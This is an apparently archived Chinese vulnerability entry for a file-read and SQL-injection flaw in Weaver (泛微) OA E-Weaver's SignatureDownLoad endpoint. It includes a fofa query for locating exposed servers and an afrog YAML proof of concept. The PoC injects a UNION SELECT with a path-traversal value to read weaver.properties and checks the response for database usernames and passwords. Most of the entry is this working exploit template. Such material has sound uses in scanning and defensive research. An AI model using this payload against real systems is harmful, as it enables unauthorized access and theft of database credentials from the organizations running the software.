---
title: 'e-cology-oa-e-weaver-signature-download: 泛微 OA E-Weaver SignatureDownLoad 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Weaver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-oa-e-weaver-signature-download.yaml
biupoc_url: https://poc.biu.life/ti/n8ZzhEnZpGGIdPKtQhiwWmV40fZwPhOuLCzKL0yvpPbWyeYft61HDYK8ouJOU6-lKm7gu4uKkqvZe-raUj4GvVeXEJYw5Wnv_7e_a1w4y9YQbnY0-D1P8I6cmulkYrZG8mT_kH-0_ID9QVKv8Xao
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Weaver-SignatureDownLoad-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.hackjie.com/docs/3329.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Weaver%20SignatureDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3SignatureDownLoad%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://stack.chaitin.com/poc/detail/602
- https://cn-sec.com/archives/2769415.html
- https://www.cnblogs.com/AtesetEnginner/p/13185614.html
---

# e-cology-oa-e-weaver-signature-download: 泛微 OA E-Weaver SignatureDownLoad 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n8ZzhEnZpGGIdPKtQhiwWmV40fZwPhOuLCzKL0yvpPbWyeYft61HDYK8ouJOU6-lKm7gu4uKkqvZe-raUj4GvVeXEJYw5Wnv_7e_a1w4y9YQbnY0-D1P8I6cmulkYrZG8mT_kH-0_ID9QVKv8Xao) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Weaver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微协同管理平台e-weaver继承e-cology八大功能模块应用，并可进一步打通企业更深层的个性管理需求，基于协同思想打造全面整合企业管理资源的环境。e-weaver基于工作流引擎＋卡片/表单＋组件模式，全面开放已有八大功能的配置应用，同时还可以根据用户个性的管理需求，增添企业独立的应用模块功能，从而形成完全符合自身企业的全面协同管理应用解决方案。泛微OA e-weaver平台SignatureDownLoad处存在敏感信息泄露漏洞，攻击者通过漏洞可以获取数据库服务器权限。fofa: app="泛微-E-Weaver"

## PoC

```yaml
id: e-cology-oa-e-weaver-signature-download

info:
  name: 泛微 OA E-Weaver SignatureDownLoad 任意文件读取
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    泛微协同管理平台e-weaver继承e-cology八大功能模块应用，并可进一步打通企业更深层的个性管理需求，基于协同思想打造全面整合企业管理资源的环境。e-weaver基于工作流引擎＋卡片/表单＋组件模式，全面开放已有八大功能的配置应用，同时还可以根据用户个性的管理需求，增添企业独立的应用模块功能，从而形成完全符合自身企业的全面协同管理应用解决方案。泛微OA e-weaver平台SignatureDownLoad处存在敏感信息泄露漏洞，攻击者通过漏洞可以获取数据库服务器权限。
    fofa: app="泛微-E-Weaver"
  reference:
    - https://mp.weixin.qq.com/s/71v9SgVLJk2jg0kBVhkTpA
  tags: ecology,file-read
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /weaver/weaver.file.SignatureDownLoad?markId=0%20union%20select%20%27../ecology/WEB-INF/prop/weaver.properties%27
    expression: response.status == 200 && response.body.bcontains(b'ecology.user=') && response.body.bcontains(b'ecology.password=')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-oa-e-weaver-signature-download-泛微-oa-e-weaver-signaturedownload-任意文件读取.yaml`](../../pocs/2025/2025_e-cology-oa-e-weaver-signature-download-泛微-oa-e-weaver-signaturedownload-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-oa-e-weaver-signature-download.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Weaver-SignatureDownLoad-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.hackjie.com/docs/3329.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Weaver%20SignatureDownLoad%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3SignatureDownLoad%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://stack.chaitin.com/poc/detail/602
- https://cn-sec.com/archives/2769415.html
- https://www.cnblogs.com/AtesetEnginner/p/13185614.html
